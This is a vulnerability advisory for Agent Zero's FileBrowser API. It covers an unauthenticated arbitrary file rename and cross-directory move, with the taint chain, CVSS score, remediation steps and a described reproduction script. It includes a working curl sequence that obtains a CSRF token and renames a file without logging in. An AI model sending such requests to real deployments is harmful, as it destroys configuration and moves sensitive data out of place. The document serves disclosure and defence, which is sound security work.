# Agent Zero `FileBrowser API` — Unauthorized Arbitrary File Rename Vulnerability Audit & Reproduction

[![CVE](https://img.shields.io/badge/CVE-PENDING-lightgrey)](https://github.com/taalsa/Agent-Zero-unauthorized-file-rename)
[![CVSS_3.1-8.2_High](https://img.shields.io/badge/CVSS_3.1-8.2_High-orange)](https://www.first.org/cvss/specification-document)
[![CWE-306](https://img.shields.io/badge/CWE-306-red)](https://cwe.mitre.org/data/definitions/306.html)
[![CWE-73](https://img.shields.io/badge/CWE-73-red)](https://cwe.mitre.org/data/definitions/73.html)
[![Status](https://img.shields.io/badge/status-draft-yellow)](https://github.com/taalsa/Agent-Zero-unauthorized-file-rename)

> **Vulnerability:** The `POST /api/rename_work_dir_file` endpoint of Agent Zero's built-in `FileBrowser` API performs no authentication — any caller with a public CSRF token (obtainable from `/api/csrf_token`) and an `Origin` header can invoke `action=rename` / `action=move`. `FileBrowser.rename_item` / `move_items` then call `os.rename` on attacker-controlled full-disk paths (`helpers/file_browser.py:210` / `:260`), enabling destructive arbitrary file rename and cross-directory move.
>
> **Impact:** An unauthenticated attacker can destructively rename arbitrary files (e.g. `settings.json` → `settings.json.bak`, breaking application configuration) and move sensitive files (e.g. `data/users.db`) into an attacker-controlled directory. Together with V4 (unauthorized delete) this forms a complete unauthorized file destruction chain. Classified as **Integrity / Availability impact**.

**Internal tracking ID:** `AZ-2026-005`

## Metadata

| Field | Value |
|---|---|
| Affected product | Agent Zero v2 (`Web API`, default no login password) |
| Vulnerable component | `api/rename_work_dir_file.py:8` (`process`) → `helpers/file_browser.py:191` (`rename_item`) → `:210` (sink-1, `os.rename`) / `:260` (sink-2, `os.rename`, `move_items`) |
| Vulnerability type | CWE-306 / CWE-73 — Missing Authentication for Critical Function / External Control of File Name or Path |
| Taint source | HTTP request body `path` / `newName` / `destinationPath` |
| Trigger condition | CSRF token + `Origin` header, no login required (same as V4) |
| CVSS 3.1 | **8.2 High** — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L` |
| Verified effect | Unauthenticated destructive rename (`settings.json` → `.bak`) + sensitive file cross-directory move (`users.db` → attacker directory `MTF5_exfil`) both verified on disk |

## Summary

Agent Zero v2 ships a built-in `FileBrowser` API exposing `POST /api/rename_work_dir_file` with `action=rename` and `action=move`. The endpoint performs no authentication — only a public CSRF token and an `Origin` header are required — and `FileBrowser._entry_path()` only checks that the supplied path is relative to the system root (`is_relative_to(C:\)`), without confining it to the application workdir. As a result, the `os.rename()` sink (`helpers/file_browser.py:210` for `rename_item`, `:260` for `move_items`) can be pointed at any file on disk.

An attacker who can send HTTP requests to the service can destructively rename arbitrary files (breaking application configuration) and move sensitive files into an attacker-downloadable directory, all without logging in.

## Vulnerability Location & Taint Chain

| Step | Function · Line | Description |
|---|---|---|
| Taint source | HTTP body `path` / `newName` / `destinationPath` | Attacker-controlled |
| Auth / CSRF | same as V4 | Public token + default allow |
| API entry | `RenameWorkDirFile.process` (`api/rename_work_dir_file.py:8`) | `action=rename` → `:55` `rename_item`; `action=move` → `:29` `move_items` |
| Path check | `_entry_path` (`helpers/file_browser.py:162`) | Only `is_relative_to(C:\)`; no workdir fence |
| Sink-1 | `os.rename` (`helpers/file_browser.py:210`) | Same-directory destructive rename |
| Sink-2 | `os.rename` (`helpers/file_browser.py:260`) | `move_items` cross-directory move |

**Taint chain:** HTTP body `path` / `newName` / `destinationPath` → `process` → `rename_item` / `move_items` → `_entry_path` (no effective check) → `os.rename` (`:210` / `:260`). The chain bypasses application-layer authentication and authorization, reaching the system call directly.

## Why This Is a Generic Defect (G1–G5)

| # | Argument | Evidence |
|---|---|---|
| G1 | Vulnerable by default | Same as V4: no password + public CSRF token |
| G2 | Multiple taint paths share one root | `rename` / `move` are two `action`s on the same endpoint, same `FileBrowser` |
| G3 | Decoupled from execution layer | Pure HTTP triggers it; standalone `exp_v5_rename.py` reproduces in seconds |
| G4 | Cross-deployment | Same route table across deployments |
| G5 | Path filtering is not a security boundary | `new_name` only filters path separators (`:195-196`); `file_path` can point anywhere on disk |

## Reproduction

### Prerequisites

Local Agent Zero v2 running (`run_ui.py`, `127.0.0.1:5000`). This vulnerability needs no LLM and no credentials; it is seconds-to-confirm deterministic.

### Run the exploit

The repository includes `exp_v5_rename.py` — a real-payload reproduction that builds a mock application directory (`MTF5_App`) outside the workdir, then renames `config/settings.json` → `.bak` and moves `data/users.db` into an attacker-controlled directory (`MTF5_exfil`).

```bash
# Real-payload mode (against the running service)
TARGET=http://127.0.0.1:5000 A0_HOME=C:\agent-zero\agent-zero-main python exp_v5_rename.py
```

Environment variables:

| Variable | Default | Meaning |
|---|---|---|
| `TARGET` | `http://127.0.0.1:5000` | Agent Zero service base URL |
| `A0_HOME` | `C:\agent-zero\agent-zero-main` | Agent Zero source root |
| `EXP_HTTP_TIMEOUT` | `20` | HTTP request timeout (seconds) |

### Real-payload targets

1. `config/settings.json` — destructively renamed to `settings.json.bak` (application configuration destroyed)
2. `data/users.db` — moved to attacker-controlled directory `MTF5_exfil` (sensitive data exfiltrated)

The payload effect is exactly the vulnerability: **unauthorized arbitrary file rename and cross-directory move**.

### Expected output (excerpt)

```
[V5] FileBrowser API 未授权任意文件重命名【真实载荷: 重命名 + 搬移】
>>> [rename] settings.json -> settings.json.bak
<<< HTTP 200 | {"data": ...}
   磁盘验证: 旧名消失=True 新名出现=True
>>> [move] data/users.db -> /MTF5_exfil (攻击者目录)
<<< HTTP 200 | {"data": ...}
   磁盘验证: 源消失=True 攻击者目录出现 users.db=True
[V5] 结果: VULNERABLE -- 未授权破坏性重命名 + 敏感文件搬出至攻击者目录
```

### Deterministic manual command

```bash
TOKEN=$(curl -s http://127.0.0.1:5000/api/csrf_token -H "Origin: http://127.0.0.1:5000" \| jq -r .token)
curl -s -X POST http://127.0.0.1:5000/api/rename_work_dir_file \
  -H "Origin: http://127.0.0.1:5000" -H "X-CSRF-Token: $TOKEN" -H "Content-Type: application/json" \
  -d '{"action": "rename", "path": "/agent-zero/agent-zero-main/usr/workdir/MTF_EXP_REN.txt", "newName": "MTF_EXP_REN_renamed.txt"}'
```

## Real-target verification (authentic payload)

Both HTTP calls return `200` and disk verification confirms: old name gone, new name/location present — `settings.json` destructively renamed to `.bak`, `users.db` moved to the attacker directory `MTF5_exfil`. Campaign-period strict two-stage testing also passed (`MTF127` rename succeeded); see `log/source_reach.jsonl`.

**VULNERABLE** — both taint paths (`rename` + `move`) are effective.

## Remediation

**P0 — Authentication + path confinement (primary fix).**  
Add API-layer authentication to `POST /api/rename_work_dir_file` (same as V4), and converge `base_dir` to the application workdir, rejecting absolute and out-of-scope paths before any `os.rename()` call.

**P1 — Protect key directories.**  
At the OS level, prohibit `rename`/`move` operations on Windows system directories, `Program Files`, and the application installation directory.

**P2 — Defence in depth.**  
Add audit logs for `move`/`rename` operations; require a second confirmation for cross-directory moves; implement a directory allow-list/block-list.

### Workaround for operators today

Disable or restrict access to the `FileBrowser` rename/move API, or run Agent Zero in an isolated container/account holding no sensitive files, and do not expose the instance to untrusted callers.

## Evidence

| # | Item | Status |
|---|---|---|
| 1 | Sink source code: `rename_item` / `move_items` call `os.rename` (`file_browser.py:210` / `:260`) | Verified |
| 2 | `exp_v5_rename.py` execution: `POST /api/rename_work_dir_file` (action=rename / move) | Verified |
| 3 | Measured output: HTTP 200, disk verification — old name gone, new name/location present | Verified |
| 4 | Disk final state: config destroyed (`.bak`) + sensitive file moved out to attacker directory | Verified |
| 5 | Campaign-period strict two-stage test: `MTF127` rename success, `MTF5_exfil` data leak | Verified |

Screenshots referenced in the audit report are stored under `screenshots/`.

## Disclosure

All testing was performed on self-owned services on a local network. No third-party system and no real credential was involved. Private addresses in logs are masked. The exploit cleans up its mock directories after running and never targets real sensitive files.

| Date | Event |
|---|---|
| 2026-11 | Code audit; unauthorized arbitrary file rename reproduced against local Agent Zero v2 |
| 2026-11 | Advisory drafted at this repository |

**Reporter:** [taalsa](https://github.com/taalsa)

## References

- Agent Zero repository — https://github.com/agent0ai/agent-zero
- `FileBrowser` API — https://github.com/agent0ai/agent-zero (helpers/file_browser.py)
- CWE-306 — https://cwe.mitre.org/data/definitions/306.html
- CWE-73 — https://cwe.mitre.org/data/definitions/73.html
- CVSS v3.1 — https://www.first.org/cvss/specification-document

## License

This repository contains vulnerability research and reproduction material for Agent Zero's `FileBrowser` API unauthorized arbitrary file rename. It is intended for defensive security, auditing, and educational use only.
